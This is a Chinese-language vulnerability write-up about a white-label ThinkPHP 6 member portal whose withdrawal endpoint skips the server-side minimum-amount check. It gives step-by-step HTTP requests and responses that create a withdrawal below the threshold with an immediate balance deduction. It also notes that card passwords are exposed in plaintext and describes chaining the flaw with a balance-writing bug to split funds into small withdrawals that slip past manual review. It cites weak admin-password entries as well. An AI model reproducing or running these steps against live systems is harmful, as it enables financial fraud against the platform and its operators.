# 白标 /dock 会员提现：服务端不校验最低提现额度

## 结论
`/dock/member/withdrawal/info` 向前端声明 `minWithdrawMoney`，但 `/dock/member/withdrawal/add` 服务端不校验该下限：任意 >0 的小额（远低于门槛）都能建单并**即时扣款**。

## 前置条件
1. 任一有效会员 token（放 `token:` 请求头，不是 Authorization）。
2. 该会员已绑定银行卡；`/dock/member/bank/all` 明文返回卡 id 与卡 password（本项目设计缺陷，可自取）。
3. 会员余额 ≥ 1。
4. 必须钉对 Host/SNI（一台 IP 承载多个白标 vhost），直连 443、绕开本机代理/TUN；DNS 为 fake-IP 时用 `--resolve` 钉真实 A。

## 指纹
`/dock` 为 ThinkPHP 6 会员侧应用，响应统一 `{"errCode":int,"errMsg":"...","data"|"dataSet":...}`；
`POST /dock/system/config/get` 匿名 200 + `errCode:0` 可作通道基线（见关联 KB 704）。

## 复现三步

### 0) 基线：取前端声明的门槛与余额
```http
POST /dock/member/withdrawal/info HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{}
```
```json
HTTP/1.1 200
{"errCode":0,"data":{"money":"15000.00","withdrawStatus":1,"minWithdrawMoney":"100","bankCount":1}}
```
记下 `minWithdrawMoney`（本例 100）与 `money`。

### 1) 低于门槛建单
```http
POST /dock/member/withdrawal/add HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{"money":"1","bankId":"<本人卡 id>","password":"<卡 password>"}
```
```json
HTTP/1.1 200   （27 字节）
{"errCode":0,"errMsg":"ok"}
```

### 2) 证明提现单真实存在
```http
POST /dock/member/withdrawal/all HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{}
```
```json
{"errCode":0,"dataSet":[{"id":127670,"memberId":<id>,"bankId":<card id>,
  "money":"1.00","realMoney":"1.00","afterMoney":"15000.00","status":"created"}]}
```

### 3) 证明扣款已发生
```http
POST /dock/member/member/currentUser HTTP/1.1
Host: <vhost>
token: <member token>
Content-Type: application/json

{}
```
`data.money` 由 `"15000.00"` 变为 `"14999.00"`。

## 判据（三条同时成立）
- `withdrawal/info` 的 `minWithdrawMoney` > 提交的 `money`；
- `withdrawal/add` 返回 `errCode = 0`；
- `withdrawal/all` 出现对应新 id，且 `currentUser.money` 减少相同金额。

只有 `errCode=0` 而没有新单/扣款，说明只是前端提示被绕过或请求打到了别的 vhost，不算成立。

## 源码层（校验链缺失）
`Withdrawal.php` 的 add 方法（约 line 60–72）校验顺序：
```
Cache 频控
→ Bank::fetch(intval(bankId)) + memberId 归属校验
→ money * 1 整数化
→ password != bankInfo.password
→ status == noWithdraw
```
全链**没有** `minWithdrawMoney` 判断；`money*1` 只做类型转换，不带上限/下限/符号校验（负数是否被接受需另行验证，不要直接假设）。

## 失败时的常见原因
- 返回 `{"errCode":-10,"errMsg":"未登陆"}`：token 放错头（应 `token:`）或已过期。
- 「提交参数错误」或 `errCode≠0`：`bankId` 不属于本人（有归属校验）、卡 password 错、账户 `status` 非 `noWithdraw`（被禁提）、或命中 Cache 频控。
- 打不到应用 / 落到默认站：Host 与 SNI 不一致，或代理改写了 DNS（用 `--resolve` 钉 IP、`--noproxy '*'`）。
- 金额被拒：`money` 传了千分位或货币符号，`money*1` 后不是数字。

## 副作用与残留
- **写操作**：真实生成提现单并立即扣款。只在自有测试账户上做，不要动真实用户。
- 本实例提现单 `127670`（`status=created`，余额 14999.00）未能在后台作废：`POST /control/member/withdrawal/delete {"id":127670}` 返回「提交参数错误」。清理需走后台审核/驳回流程或直接改库。
- 危害定位 low：单次只是「绕过最低提现门槛」，本身不放大金额。但与 `/dock/member/member/updateUser` 批量赋值可自写余额（KB 690）组合时，可把任意余额拆成大量低于人工审核阈值的小额提现单，绕开运营审核规则。

## 关联条目
- 同产品 /dock 未授权读运营配置：`whitelabel-dock-system-config-get-unauth`（KB 704）
- 同产品 /dock `member/member/updateUser` 批量赋值可自写余额/token：`pad-dock-member-updateuser-mass-assignment-balance-credit-to`（KB 690）
- 进入 /control 后台的弱口令面：`pad-global-control-admin-login-weakpass-admin1-token`（KB 679）、`pad-control-admin-login-weakpass-jishu-123123-crossbrand-sup`（KB 687）